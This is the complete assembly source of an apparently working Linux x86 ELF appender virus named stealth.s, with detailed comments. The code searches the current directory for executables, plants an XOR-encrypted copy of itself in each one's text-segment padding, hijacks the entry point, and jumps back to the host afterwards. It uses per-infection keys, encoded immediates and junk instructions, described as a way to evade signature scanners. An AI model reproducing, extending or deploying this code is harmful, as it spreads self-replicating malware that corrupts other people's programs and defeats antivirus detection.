# ============================================================================
# stealth.s - encrypted ELF x86 appender virus
# ============================================================================
# Same appender as appender.s, but the copy planted inside each infected
# host is stored XOR-encrypted, so a static scanner can no longer find the
# 15-byte signature (the find_patch_point code / the exit pattern) in the
# infected file.
#
# Host padding layout:
#
#   +------------------+------------------------+
#   | decrypt stub     | ciphertext body        |
#   | (plaintext)      | (XOR'd with one key)    |
#   +------------------+------------------------+
#   ^ e_entry points here (the stub)
#
# At infection time (the appender):
#   1. scans its own plaintext body for the exit patch point -> exitoff
#   2. keys: K1 = the carrier's stub key (the byte before the body; 0 for
#      the appender itself), K2 = fresh random (time() ^ mmap addr),
#      M = K1 ^ K2
#   3. copies the stub into the padding and re-encodes its six register
#      immediates with M (the stub is polymorphic: no fixed strings)
#   4. writes K2 into the stub's key slot
#   5. copies the body byte-wise, XOR'd with K2, substituting the seven
#      exit-patch bytes (bd <host entry> ff e5) while encrypting, so the
#      decrypted body already contains the jump back to the host
#   6. points e_entry at the stub
#
# At run time (the host):
#   the kernel jumps to the stub, which
#   1. reads K from its key slot, replicates it into K4 (imul trick) and
#      rides K4 in %ebp as mmap2's fd argument - MAP_ANONYMOUS ignores
#      fd, so K4 survives the syscall for free
#   2. mmap2's an anonymous RWX buffer and fills it with the stub (rep
#      movsb, immediates still encrypted - they were decoded in registers)
#      followed by the copy-decrypted body (dword-wise XOR with K4).
#      Copy-decrypting to a fresh buffer is required twice over: the
#      padding lives in the host's read-only text segment, and the mapping
#      is file-backed - dirty pages would be written back and the file
#      would silently decrypt itself on disk. An anonymous mapping never
#      does. The stub copy matters too: a heap-resident copy of the virus
#      needs the stub bytes in memory to plant them into further victims.
#   3. jumps to body+5 ('main'), the same entry the plain appender uses
#      (entry = buffer + stub len + 5 skips the leading 'call vstart_addr')
#
# The stub deliberately sits before _vstart so the jmp trick's length
# measurement of the body ([_vstart, _vend)) is unchanged.
# ============================================================================

.section .text

# ----------------------------------------------------------------------------
# the decrypt stub - the only plaintext left in an infected host, and it is
# polymorphic: every 4-byte register immediate is stored XOR-encrypted with
# the per-infection mask M (= K1 ^ K2, see the appender's infect) and
# decoded at run time by XOR'ing it with K4 = K replicated across all four
# bytes, where K is the key byte in the stub's key slot. no fixed byte
# sequence survives between infections - the longest fixed run left is the
# decrypt loop itself.
#
# K4 rides in %ebp, which doubles as mmap2's fd argument: MAP_ANONYMOUS
# makes the kernel ignore fd, so K4 survives the syscall for free.
# ----------------------------------------------------------------------------
_stub:
    call stub_addr            # push the address of stub_addr (next insn)

stub_addr:
    pop  %ebp                 # ebp = stub_addr = _stub + 5 (position indep)
    push %ebp                 # save it (popped back into ecx after mmap2)

    # junk placeholder: 8 bytes the appender overwrites with random
    # push/pop pairs when it plants the stub. keeping the junk in the
    # source means every carrier (the appender's own .text, a file,
    # the heap) has the same stub length and the same self-relative
    # offsets, so a heap-resident copy can plant the stub verbatim
    .byte 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90

    # read the key byte from the slot and replicate it across all four
    # bytes: K4 = K | K<<8 | K<<16 | K<<24 (the imul trick). the disp8
    # is a placeholder - the appender rewrites it when it plants the
    # stub (the slot sits 8 bytes of junk further down)
    movzbl 93(%ebp), %ebx          # ebx = K
    imul $0x01010101, %ebx, %ebx    # ebx = K4
    mov  %ebx, %ebp                 # ebp = K4 (doubles as mmap2's fd arg)

    # mmap2(NULL, LEN, RWX, MAP_PRIVATE|MAP_ANONYMOUS, K4, 0)
    # i386 mmap2 args: ebx=addr ecx=len edx=prot esi=flags ebp=fd edi=off
    # every immediate is stored encrypted: mov $enc,%reg; xor %ebp,%reg.
    # each IA_ label sits on the 1-byte opcode so the appender knows where
    # the immediate bytes are. the +5 on the length: the jmp trick measures
    # vend as the return address of 'call vend_addr', so the body is
    # [_vstart, _vend+5) and the trailing call is part of the payload
    IA_MMAP:
    mov  $192, %eax           # mmap2
    xor  %ebp, %eax
    xor  %ebx, %ebx           # addr = NULL, let the kernel pick
    IA_LEN:
    mov  $(stub_end - _stub + _vend + 5 - _vstart), %ecx   # len = stub + body
    xor  %ebp, %ecx
    IA_PROT:
    mov  $7, %edx             # prot = RWX
    xor  %ebp, %edx
    IA_FLAGS:
    mov  $34, %esi            # flags = MAP_PRIVATE|MAP_ANONYMOUS
    xor  %ebp, %esi
    xor  %edi, %edi           # offset = 0 (fd = ebp = K4, ignored)
    int  $0x80
    # on failure eax < 0 and we would copy into garbage; an anonymous
    # mapping of ~1.5k never fails in practice
    mov  %eax, %edi           # edi = dest

    # copy the whole stub [_stub, stub_end) to dest with rep movsb. the
    # copy keeps the stub's immediates encrypted (they were decoded in
    # registers, the bytes never change) - a heap-resident copy needs the
    # stub bytes in memory to plant them into further victims.
    pop  %ecx                 # ecx = stub_addr
    sub  $5, %ecx             # ecx = _stub (include the leading call)
    mov  %ecx, %esi           # esi = src
    IA_CLEN:
    mov  $(stub_end - _stub), %ecx   # count = STUB_LEN
    xor  %ebp, %ecx
    rep  movsb                # dest[0..STUB_LEN) = stub
    # after the copy: esi = stub_end == start of the file ciphertext,
    #                 edi = dest + STUB_LEN == start of the body buffer

    # jump target: body+5 is 'main', the same entry the plain appender
    # uses (the leading 'call vstart_addr' is skipped)
    lea  5(%edi), %edx        # edx = dest + STUB_LEN + 5

    # copy-decrypt the body four bytes at a time: ciphertext in the file
    # mapping -> heap. in-place decryption is impossible: the padding lives
    # in the host's read-only text segment, and the mapping is file-backed,
    # so dirty pages would be written back and the file would silently
    # decrypt itself on disk. an anonymous buffer never does. the rounded
    # dword count over-copies at most 3 bytes into the page's zero tail
    IA_VLEN:
    mov  $((_vend + 5 - _vstart + 3) / 4), %ebx   # count in dwords
    xor  %ebp, %ebx
decrypt:
    movl (%esi), %eax         # ciphertext dword
    xorl %ebp, %eax           # XOR with K4
    movl %eax, (%edi)         # store plaintext dword at dest
    add  $4, %esi
    add  $4, %edi
    dec  %ebx
    jnz  decrypt

    jmp  *%edx                # into the decrypted body

# key slot: the appender overwrites this byte when it plants the stub
KEY:
    .byte 0
stub_end:

# ============================================================================
# the virus body: [_vstart, _vend) - copied (XOR'd) into each host
# ============================================================================
_vstart:
    call vstart_addr

.globl main
main:
    # print the infect message
    mov $4, %eax
    mov $0, %ebx
    # push the string 'infect\0' onto the stack in hex in reverse order
    pushl $0x000a7463 
    pushl $0x65666e69
    # use stack pointer as string address to write
    mov %esp, %ecx
    mov $7, %edx
    int $0x80

    # open current directory for file scan
    mov $5, %eax
    pushw $0x002e  # hex encoded '.'
    mov %esp, %ebx
    xor %ecx, %ecx
    movb $2, %dl
    int $0x80

    # space on stack for local vars (24 on stack + 12)
    # dirent, dirfd, diroff, hostfd, hostsz, mmap addr, vstart, vend and vlen
    sub $24, %esp
    # directory fd
    mov %eax, 4(%esp)
    # initialise dirent offset
    movl $0, 8(%esp)

    # allocate heap space for dirent
    movb $45, %al   
    xor %ebx, %ebx
    int $0x80
    addw $300, %ax
    xchg %eax, %ebx
    movb $45, %al
    int $0x80
    # addr on heap for dirent
    sub $300, %eax  
    mov %eax, (%esp)

filescan:
    # getdents
    mov $141, %eax
    mov 4(%esp), %ebx
    mov (%esp), %ecx
    mov $300, %edx
    int $0x80


    # no valid files left
    cmp $0, %eax
    jle exit

dirents:
    # dirent addr+offset
    mov (%esp), %ebx
    add 8(%esp), %ebx

    # no more dirent structs
    cmpw $0, 8(%ebx)
    je filescan
    # next dirent struct
    movw 8(%ebx), %ax
    addw %ax, 8(%esp)

openfile:
    # open file
    mov $5, %eax
    # filename in dirent
    add $10, %ebx
    # r/w mode
    mov $2, %ecx
    xor %edx, %edx
    int $0x80
    cmpb $0, %al
    jl dirents


    # mmap host
    call mmap
    # save fd for close
    mov %ebx, 12(%esp)
    # save filesz for unmap
    mov %ecx, 16(%esp)
    cmp $-1, %eax
    je exit

    # save addr
    mov %eax, 20(%esp)


    # use the jmp trick to get the virus length
    jmp _vstart

vstart_addr:
    pop %edi
    # account for the call instruction
    sub $5, %edi


    mov %edi, 24(%esp)


    jmp _vend

vend_addr:
    pop %esi


    mov %esi, 28(%esp)


    # virus len
    mov %esi, 32(%esp)
    sub %edi, 32(%esp)


    # check host is an elf exe with enough padding
    # the padding must fit the stub and the body
    mov 32(%esp), %edi
    add $(stub_end - _stub), %edi
    call isinfectable
    # padding offset
    cmp $0, %ebx
    je unmap

    # infect the host
    mov 24(%esp), %edi
    mov 28(%esp), %esi
    call infect

unmap:
    # msync
    mov 20(%esp), %ebx  # addr
    mov 16(%esp), %ecx  # len
    mov $4, %edx
    mov $144, %eax
    int $0x80


    # file size
    mov 16(%esp), %ecx
    mov 20(%esp), %ebx
    mov $91, %eax
    int $0x80


close_file:
    # closefile
    mov $6, %eax
    mov 12(%esp), %ebx
    int $0x80


    jmp dirents

exit:
    mov $6, %eax
    mov 4(%esp), %ebx
    int $0x80

    # clean up for the host
    add $36, %esp
    xor %eax, %eax
    xor %ebx, %ebx
    xor %ecx, %ecx
    xor %edx, %edx
    xor %edi, %edi
    xor %esi, %esi

    # only exit when the virus has not infected 
    # a host otherwise the exit call is patched 
    # to jump to host entry point
    movb $1, %al
    xor %ebx, %ebx
    int $0x80
    # space for patch point
    nop; nop; nop; nop; nop
mmap:
    # arguments:
    #  eax: fd to host
    # return:
    #  eax: 0 on fail mapped address on success
    #  ebx: fd to host
    #  ecx: file size

    push %eax
    # allocate space for stat struct
    mov $45, %eax   
    xor %ebx, %ebx
    int $0x80
    add $88, %eax
    xchg %eax, %ebx
    movb $45, %al 
    int $0x80
    sub $88, %eax
    mov %eax, %esi

    push %eax

    # find file size
    mov $108, %eax
    mov 4(%esp), %ebx

    # space for struct
    mov (%esp), %ecx
    int $0x80
    cmp $0, %eax
    jl mmap_fail

    # file size for lseek and mmap
    # st_size lives at offset 44 in the i386 stat struct
    # (offset 20 is st_nlink, which is 1 -> mmap len 0 -> fail)
    mov %ecx, %edx
    mov 44(%edx), %ecx
    # make sure file is not empty
    cmp $0, %ecx
    jle mmap_fail

    # lseek to end
    mov $19, %eax
    mov $2, %edx
    int $0x80
    cmp $0, %eax
    jl mmap_fail

    # mmap host 
    mov $192, %eax
    # fd
    mov %ebx, %edi
    xor %ebx, %ebx
    sub $0x1, %ecx
    mov $0x3, %edx
    mov $0x1, %esi
    xor %ebp, %ebp
    int $0x80
    cmp $-1, %eax
    je mmap_fail
    jmp mmap_succ

mmap_fail:
    mov $-1, %eax

mmap_succ:
    mov %edi, %ebx
    add $8, %esp
    ret

find_tphdr:
    # arguments
    #  eax: pointer mmap file
    # return
    #  ebx: pointer to text phdr (0 on fail)
    #  ecx: number of remaining phdrs

    # number of phdrs
    xor %ecx, %ecx
    movw 44(%eax), %cx
    # goto phdr
    mov %eax, %esi
    add 28(%eax), %esi

read_phdr:
    # no more phdrs remain
    cmpw $0, %cx
    jle tphdr_fail
    subw $1, %cx

    # check p_type is loadable
    cmpb $1, (%esi)
    jne next_phdr

    # finally check it is r_x mode
    # note: p_offset used to be 0 but modern linkers
    # page-align the text segment at 0x1000; the
    # vaddr - offset delta is still 0x08048000 so the
    # entry point trick and padding math still hold
    cmp $5, 24(%esi)
    jne next_phdr
    jmp tphdr_succ

next_phdr:
    # increment by phensize in the ehdr
    addw 42(%eax), %si
    jmp read_phdr

tphdr_fail:
    xor %ebx, %ebx
    ret

tphdr_succ:
    mov %esi, %ebx
    ret

isinfectable:
    # arguments
    #  eax: memory location of mapped file
    #  ebx: offset into file of text 
    #       section padding (0 if fail)
    #  edi: stub length + virus length
    #       (the padding must fit both)

    # check file for elf magic number
    cmpl $0x464c457f, (%eax)
    jne notinfectable

    # check e_type for executable flag so we 
    # don't infect object files and libraries
    cmpw $2, 16(%eax)
    jne notinfectable

    # check e_machine type is intel 386
    cmpw $3, 18(%eax)
    jne notinfectable

    # check elf version is current
    cmp $1, 20(%eax)
    jne notinfectable

    # add phdr offset to mmap address
    mov %eax, %esi
    add 28(%eax), %esi 
    # no phdrs
    cmp $0, 28(%eax)
    je notinfectable

    call find_tphdr
    cmp $0, %ecx
    je notinfectable

    # determine space at the end of the
    # text segment using vaddr and filesz
    mov 8(%ebx), %ecx   
    add 16(%ebx), %ecx
    mov $4095, %edx     
    and %ecx, %edx
    mov $4096, %ecx
    sub %edx, %ecx     

    # check padding will fit stub and virus
    cmp %edi, %ecx
    jle notinfectable

    # use p_offset and p_filesz to calc
    # offset to text section padding
    xor %ecx, %ecx
    addw 4(%ebx), %cx   
    addw 16(%ebx), %cx  
    mov %ecx, %ebx
    mov 8(%esi), %ecx
    ret

notinfectable:
    xor %ebx, %ebx
    ret

find_exitoff:
    # arguments
    #  edi: start of the body (vstart)
    #  esi: end of the body (vend)
    # return
    #  ebx: offset of the exit patch point from the body start
    #       (-1 on fail; can only fail on a body that is not ours)

    # the exit region of the body contains, in order:
    #   31 ff 31 f6     xor %edi,%edi ; xor %esi,%esi
    #   b0 01 31 db     mov $1,%al    ; xor %ebx,%ebx
    #   cd 80           int $0x80
    #   nop x5          patch space
    # the patcher overwrites 'cd 80' plus three nops with
    #   bd <host entry> ff e5   ==   mov $entry,%ebp ; jmp *%ebp
    # at exitoff+8, so scan for the first occurrence of the dword
    # pair 0xf631ff31 / 0xdb3101b0
    mov %edi, %eax           # eax = scan pointer

find_ep_scan:
    cmpl $0xf631ff31, (%eax)
    jne find_ep_next
    cmpl $0xdb3101b0, 4(%eax)
    jne find_ep_next
    # found: return the offset from the body start
    sub %edi, %eax
    mov %eax, %ebx
    ret

find_ep_next:
    inc %eax
    cmp %esi, %eax
    jb find_ep_scan
    # not found
    mov $-1, %ebx
    ret

enc_imm:
    # arguments
    #  edi: address of the 4-byte immediate to encode
    #  dl:  the mask (M)
    # XORs the four bytes at (%edi) with %dl, in place
    movb (%edi), %al
    xorb %dl, %al
    movb %al, (%edi)
    inc  %edi
    movb (%edi), %al
    xorb %dl, %al
    movb %al, (%edi)
    inc  %edi
    movb (%edi), %al
    xorb %dl, %al
    movb %al, (%edi)
    inc  %edi
    movb (%edi), %al
    xorb %dl, %al
    movb %al, (%edi)
    ret

infect:
    # arguments: 
    #  eax contains ptr to mmap memory host
    #  ebx offset to padding in host
    #  edi and esi are start and end addr
    # local variable space (32 bytes):
    #   0: virus end        4: virus start    8: virus len
    #  12: mmap addr       16: padding addr   20: padding offset
    #  24: exitoff         28: key (low byte)
    # (24(%ebp) and beyond belong to main's frame: 24(%ebp) is the
    #  mmap address, used to reach the elf header)
    mov %esp, %ebp
    sub $32, %esp

    # virus end addr
    mov %esi, (%esp)
    # virus start addr
    mov %edi, 4(%esp)
    # virus length
    mov %esi, 8(%esp)
    sub %edi, 8(%esp)
    # mmap addr
    mov %eax, 12(%esp)
    # location of padding in host
    mov %ebx, 20(%esp)
    add %ebx, %eax
    mov %eax, 16(%esp)

    # --- 1. find the exit patch point in our own plaintext body ---
    # this has to happen before the copy: once the body is encrypted
    # the pattern only exists as ciphertext
    mov 4(%esp), %edi
    mov (%esp), %esi
    call find_exitoff
    mov %ebx, 24(%esp)

    # --- 2. keys ---
    # K1: the carrier's stub key - the byte right before the body, i.e.
    #     the key slot of the stub this copy was planted with. for the
    #     appender itself that slot is still .byte 0; a heap-resident
    #     copy carries the key it was planted with.
    # K2: fresh random key for this victim: low byte of time() ^ mmap addr
    # M  = K1 ^ K2: the mask the stub's immediates get re-encoded with -
    #     the appender's plaintext immediates (K1 = 0) become orig^K2 and
    #     a heap copy's K1-encoded immediates become orig^K2 too, so the
    #     victim's stub always decodes with K2 from its own slot
    mov $13, %eax            # time
    xor %ebx, %ebx           # tloc = NULL
    int $0x80
    xor 12(%esp), %eax
    movb %al, 28(%esp)       # K2
    mov 4(%esp), %ecx        # vstart
    movzbl -1(%ecx), %edx    # K1 = the byte before the body
    xorb 28(%esp), %dl       # M = K1 ^ K2
    movb %dl, 30(%esp)       # stash M

    # --- 3. copy the stub into the padding, encoding its immediates ---
    # the stub is copied in three pieces: the head [0,7) (call/pop/push),
    # 8 bytes of junk (four push/pop pairs picked from K2's bits - they
    # are harmless and they break up the stub's fixed prefix so no long
    # fixed string survives between infections), then the tail
    # [7, STUB_LEN). every stub offset past the junk shifts by 8.
    # src = vstart + (_stub - _vstart)  (the stub sits before the body)
    mov 4(%esp), %ecx
    add $(_stub - _vstart), %ecx
    mov 16(%esp), %esi
    mov $7, %ebx
copy_stub:
    movb (%ecx), %al
    movb %al, (%esi)
    inc %ecx
    inc %esi
    dec %ebx
    jnz copy_stub


    # junk: four 2-byte push/pop pairs from the pool, picked two bits
    # at a time from K2. ecx (the stub source pointer) is saved across
    # the loop - the pool-entry lea clobbers it
    movzbl 28(%esp), %ebx        # K2
    push %ecx
    lea junk_pool, %edi
    mov $4, %edx
junk_loop:
    movzbl %bl, %eax           # zero-extend: lea below uses the full eax
    and $3, %al
    lea (%edi,%eax,2), %ecx      # pool entry
    movb (%ecx), %al
    movb %al, (%esi)
    movb 1(%ecx), %al
    movb %al, 1(%esi)
    add $2, %esi
    shr $2, %bl
    dec %edx
    jnz junk_loop
    pop %ecx


    # stub tail [15, STUB_LEN): skip the junk placeholder in the source
    add $8, %ecx
    mov $(stub_end - _stub - 15), %ebx
copy_stub_tail:
    movb (%ecx), %al
    movb %al, (%esi)
    inc %ecx
    inc %esi
    dec %ebx
    jnz copy_stub_tail


    # --- 3b. fix up the stub's junk-adjusted bytes ---
    # the slot disp8: the movzbl sits right after the junk (stub offset
    # 15) and the disp8 is its fourth byte; the value is the slot offset
    # from stub_addr, shifted by the junk
    mov 16(%esp), %esi
    add $18, %esi
    movb $(KEY - stub_addr), (%esi)


    # the six mov-immediates inside the stub were copied as-is; XOR
    # each 4-byte immediate with M so no fixed bytes survive between
    # infections (each IA_ label sits on the 1-byte opcode, the
    # immediate follows it)
    mov 16(%esp), %edi
    movzbl 30(%esp), %edx
    add $(IA_MMAP - _stub + 1), %edi
    call enc_imm
    mov 16(%esp), %edi
    movzbl 30(%esp), %edx
    add $(IA_LEN - _stub + 1), %edi
    call enc_imm
    mov 16(%esp), %edi
    movzbl 30(%esp), %edx
    add $(IA_PROT - _stub + 1), %edi
    call enc_imm
    mov 16(%esp), %edi
    movzbl 30(%esp), %edx
    add $(IA_FLAGS - _stub + 1), %edi
    call enc_imm
    mov 16(%esp), %edi
    movzbl 30(%esp), %edx
    add $(IA_CLEN - _stub + 1), %edi
    call enc_imm
    mov 16(%esp), %edi
    movzbl 30(%esp), %edx
    add $(IA_VLEN - _stub + 1), %edi
    call enc_imm

    # --- 4. write K2 into the stub's key slot (junk-shifted) ---
    mov 16(%esp), %esi
    add $(KEY - _stub), %esi
    movzbl 28(%esp), %eax
    movb %al, (%esi)

    # --- 5. copy the body, encrypted ---
    # phase A: bytes [0, exitoff+8)           XOR'd with the key
    # phase B: the 7 exit-patch bytes at exitoff+8   substituted
    # phase C: bytes [exitoff+15, vlen)       XOR'd with the key

    # phase A
    mov 4(%esp), %ecx        # src = vstart
    mov 16(%esp), %esi       # dst = padding addr
    add $(stub_end - _stub), %esi   # ... + stub len (ciphertext follows the stub)
    mov 24(%esp), %ebx
    add $8, %ebx             # count = exitoff + 8
    movzbl 28(%esp), %edx    # key
copy_body:
    movb (%ecx), %al
    xorb %dl, %al
    movb %al, (%esi)
    inc %ecx
    inc %esi
    dec %ebx
    jnz copy_body

    # phase B: the exit patch. the decrypted body must jump to the
    # host's original entry once the scan finishes. the appender
    # knows the entry (it is about to overwrite e_entry anyway) and
    # writes the patched bytes straight into the ciphertext, so the
    # stub needs no patching logic of its own:
    #   bd <host entry> ff e5  ==  mov $entry,%ebp ; jmp *%ebp
    mov 24(%ebp), %edx       # mmap addr == elf header
    mov 24(%edx), %ecx       # host original entry point
    mov 16(%esp), %esi       # padding addr
    add $(stub_end - _stub), %esi   # + stub len
    add 24(%esp), %esi       # + exitoff
    add $8, %esi             # + 8 -> exit patch point
    push %ecx                # park the entry for byte-wise extraction
    movzbl 32(%esp), %edx    # key (locals shifted +4 by the push)
    movb $0xbd, %al
    xorb %dl, %al
    movb %al, (%esi)
    movb 0(%esp), %al        # entry byte 0
    xorb %dl, %al
    movb %al, 1(%esi)
    movb 1(%esp), %al        # entry byte 1
    xorb %dl, %al
    movb %al, 2(%esi)
    movb 2(%esp), %al        # entry byte 2
    xorb %dl, %al
    movb %al, 3(%esi)
    movb 3(%esp), %al        # entry byte 3
    xorb %dl, %al
    movb %al, 4(%esi)
    movb $0xff, %al          # ff e5: jmp *%ebp
    xorb %dl, %al
    movb %al, 5(%esi)
    movb $0xe5, %al
    xorb %dl, %al
    movb %al, 6(%esi)
    pop %ecx                 # restore the entry

    # phase C: the tail after the patch region
    mov 8(%esp), %ebx        # vlen
    sub 24(%esp), %ebx       # - exitoff
    sub $15, %ebx            # - patch region (8 + 7 bytes)
    mov 4(%esp), %ecx        # src = vstart
    add 24(%esp), %ecx
    add $15, %ecx
    mov 16(%esp), %esi       # dst = padding addr
    add $(stub_end - _stub), %esi   # + stub len
    add 24(%esp), %esi       # + exitoff
    add $15, %esi
    movzbl 28(%esp), %edx    # key
copy_tail:
    movb (%ecx), %al
    xorb %dl, %al
    movb %al, (%esi)
    inc %ecx
    inc %esi
    dec %ebx
    jnz copy_tail

    # --- 6. overwrite the host entry point with the stub ---
    # stub vaddr = 0x08048000 + padding offset (the text segment's
    # vaddr - p_offset delta). no +5 this time: the stub itself is
    # the entry point
    mov 24(%ebp), %edx       # mmap addr == elf header
    mov 24(%edx), %ecx       # host original entry point
    mov 20(%esp), %ebx       # padding offset
    add $0x08048000, %ebx
    mov %ebx, 24(%edx)       # e_entry = stub

    # --- 7. update filesz and memsz of the text phdr ---
    mov 12(%esp), %eax
    call find_tphdr
    cmp $0, %ebx

end_tphdr:
    je end_infect
    mov 8(%esp), %edx        # vlen
    add $(stub_end - _stub), %edx   # + stub length
    add %edx, 16(%ebx)       # p_filesz
    add %edx, 20(%ebx)       # p_memsz

end_infect:
    mov %ebp, %esp
    ret

_vend:
    call vend_addr

# push/pop pairs used as junk inside the planted stub - picked from K2's
# bits by the appender when it copies the stub. lives after _vend so it
# is outside the body: never copied into victims, never encrypted
junk_pool:
    .byte 0x50, 0x58     # push %eax; pop %eax
    .byte 0x52, 0x5a     # push %edx; pop %edx
    .byte 0x51, 0x59     # push %ecx; pop %ecx
    .byte 0x53, 0x5b     # push %ebx; pop %ebx
